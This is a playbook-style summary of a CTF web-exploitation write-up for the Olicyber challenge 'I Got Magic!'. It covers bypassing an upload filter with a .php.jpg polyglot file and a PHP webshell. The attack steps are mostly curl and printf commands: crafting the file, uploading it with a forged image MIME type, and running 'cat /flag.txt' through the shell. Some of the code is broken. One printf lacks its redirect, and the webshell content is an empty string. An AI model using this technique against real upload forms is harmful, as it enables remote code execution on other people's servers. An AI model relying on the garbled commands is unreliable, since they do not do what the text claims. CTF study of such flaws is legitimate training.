# I Got Magic!

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-08B06CA8FA6FEC3F`
> Repository: AnouarVision/ctf-writeups
> Original path: Olicyber/OIC/Web Security/13 - IGotMagic!/writeup-en.md
> Source: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/Olicyber/OIC/Web%20Security/13%20-%20IGotMagic!/writeup-en.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** Unknown
**Difficulty:** 

## Description

This web page is so boring, I can only upload pictures of my favorite kittens. Can you do something more interesting? The objective is to bypass the upload filter and upload a PHP webshell to execute remote commands (RCE). The flag is located in /flag.txt.

## Concept

The site allows image uploads. The server validates the file type by checking the MIME type (image/jpeg), but does not analyze the file content or block double extensions. This allows us to upload a file with .php.jpg extension that contains executable PHP code.

## Objective

Reproduce the documented solution for I Got Magic! and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step 2 — Payload Creation
- Step 3 — File Upload
- Step 4 — Command Execution via Webshell
- Step 4 — Command Execution via Webshell (command 2)

## Tools

curl, file

## Phases

### analysis: Step 2 — Payload Creation

We create a file with a valid JPEG header followed by a PHP webshell:

```bash
# Generate a minimal valid JPEG (header + EOF marker)
printf '\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00\xff\xd9' \
/tmp/igotmagic.php.jpg

# Append the PHP webshell to the end of the JPEG
printf '' \
  >> /tmp/igotmagic.php.jpg

echo "Payload created"
```

### exploitation: Step 3 — File Upload

Output: The server accepted the file because the MIME type was image/jpeg.

```bash
curl -s -X POST http://got-magic.challs.olicyber.it/ \
  -F "image=@/tmp/igotmagic.php.jpg;type=image/jpeg" \
  -F "submit=Upload" \
  | grep -oP 'uploads/[^\s"<]+'
```

**Expected:** uploads/1773312376igotmagic.php.jpg

### exploitation: Step 4 — Command Execution via Webshell

Output:

```bash
curl -s "http://got-magic.challs.olicyber.it/uploads/1773312376igotmagic.php.jpg?cmd=cat+/flag.txt"
```

### exploitation: Step 4 — Command Execution via Webshell (command 2)

Output:

Documented artifact:
flag{...}

## Source

- Repository: `AnouarVision/ctf-writeups`
- Path: `Olicyber/OIC/Web Security/13 - IGotMagic!/writeup-en.md`
- Commit: `dff6609cbff33e8f116a5157790641860c4357a0`
- URL: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/Olicyber/OIC/Web%20Security/13%20-%20IGotMagic!/writeup-en.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
